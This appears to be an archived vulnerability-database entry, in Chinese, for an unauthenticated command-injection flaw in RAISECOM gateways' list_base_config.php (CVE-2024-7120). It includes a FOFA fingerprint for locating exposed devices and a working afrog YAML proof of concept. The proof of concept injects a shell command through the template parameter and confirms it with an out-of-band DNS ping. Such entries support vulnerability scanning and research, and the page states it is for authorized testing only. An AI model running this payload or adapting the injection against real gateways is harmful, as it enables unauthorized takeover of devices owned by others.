---
title: 'raisecom-gateway-list-base-config-rce: 瑞斯康达RAISECOM网关设备list_base_config.php远程命令执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: RAISECOM
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/raisecom-gateway-list-base-config-rce.yaml
biupoc_url: https://poc.biu.life/ti/5j4u8C1dLGRwQ2S7STElqKSvishTlw-SKsjuU3EKiK_LD0EUCtrIuvAQR4D6-P87rbOuTaDKRRM8QmSuad0H-73JjqShydwh5-1wAzNZR7FnT5qlWSJErYFQTkWm7gqZlq8S6jcx3MAvs3t-SJBvWIKm9HbDP-PQW3q7hGWkH3IC4VDlm6Dy_w
references:
- https://github.com/admin772/POC/blob/main/RAISECOM%E7%BD%91%E5%85%B3%E8%AE%BE%E5%A4%87/RAISECOM%E7%BD%91%E5%85%B3%E8%AE%BE%E5%A4%87list_base_config.php%E5%AD%98%E5%9C%A8%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/fengzun/articles/18335807
- https://www.anquanke.com/post/id/300476
- https://www.wwlib.cn/index.php/artread/artid/12523.html
- https://www.ddpoc.com/DVB-2024-7656.html
- https://github.com/gh-ost00/CVE-2024-7120
- https://isc.sans.edu/diary/31292
- https://nvd.nist.gov/vuln/detail/CVE-2024-7120
- https://netsecfish.notion.site/Command-Injection-Vulnerability-in-RAISECOM-Gateway-Devices-673bc7d2f8db499f9de7182d4706c707
- https://securityonline.info/raisecom-gateways-exposed-remote-command-execution-flaw-impacts-25000-devices/
- https://vuldb.com/?id.272451
---

# raisecom-gateway-list-base-config-rce: 瑞斯康达RAISECOM网关设备list_base_config.php远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/5j4u8C1dLGRwQ2S7STElqKSvishTlw-SKsjuU3EKiK_LD0EUCtrIuvAQR4D6-P87rbOuTaDKRRM8QmSuad0H-73JjqShydwh5-1wAzNZR7FnT5qlWSJErYFQTkWm7gqZlq8S6jcx3MAvs3t-SJBvWIKm9HbDP-PQW3q7hGWkH3IC4VDlm6Dy_w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：RAISECOM
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

瑞斯康达-多业务智能网关 list_base_config.php 存在远程命令执行漏洞，未经身份验证的远程攻击者可通过该漏洞在服务器端任意执行代码，写入后门，获取服务器权限，进而控制整个 web 服务器。fofa: body="/images/raisecom/back.gif" && title=="Web user login"

## PoC

```yaml
id: raisecom-gateway-list-base-config-rce

info:
  name: 瑞斯康达RAISECOM网关设备list_base_config.php远程命令执行漏洞
  author: avic123
  severity: critical
  verified: true
  description: |
    瑞斯康达-多业务智能网关 list_base_config.php 存在远程命令执行漏洞，未经身份验证的远程攻击者可通过该漏洞在服务器端任意执行代码，写入后门，获取服务器权限，进而控制整个 web 服务器。
    fofa: body="/images/raisecom/back.gif" && title=="Web user login"
  reference:
    - https://cn-sec.com/archives/3012620.html
  tags: raisecom,geteway,rce
  created: 2025/3/28

set:
  oob: oob()
  oobDNS: oob.DNS
rules:
  r0:
    request:
      method: GET
      path: /vpn/list_base_config.php?type=mod&parts=base_config&template=%24(ping%20-c%203%20{{oobDNS}})
    expression: response.status == 200 && oobCheck(oob, oob.ProtocolDNS, 3)
expression: r0()
```

独立文件：[`pocs/2025/2025_raisecom-gateway-list-base-config-rce-瑞斯康达raisecom网关设备list-base-config-php远程命令执行漏洞.yaml`](../../pocs/2025/2025_raisecom-gateway-list-base-config-rce-瑞斯康达raisecom网关设备list-base-config-php远程命令执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/raisecom-gateway-list-base-config-rce.yaml
- https://github.com/admin772/POC/blob/main/RAISECOM%E7%BD%91%E5%85%B3%E8%AE%BE%E5%A4%87/RAISECOM%E7%BD%91%E5%85%B3%E8%AE%BE%E5%A4%87list_base_config.php%E5%AD%98%E5%9C%A8%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/fengzun/articles/18335807
- https://www.anquanke.com/post/id/300476
- https://www.wwlib.cn/index.php/artread/artid/12523.html
- https://www.ddpoc.com/DVB-2024-7656.html
- https://github.com/gh-ost00/CVE-2024-7120
- https://isc.sans.edu/diary/31292
- https://nvd.nist.gov/vuln/detail/CVE-2024-7120
- https://netsecfish.notion.site/Command-Injection-Vulnerability-in-RAISECOM-Gateway-Devices-673bc7d2f8db499f9de7182d4706c707
- https://securityonline.info/raisecom-gateways-exposed-remote-command-execution-flaw-impacts-25000-devices/
- https://vuldb.com/?id.272451
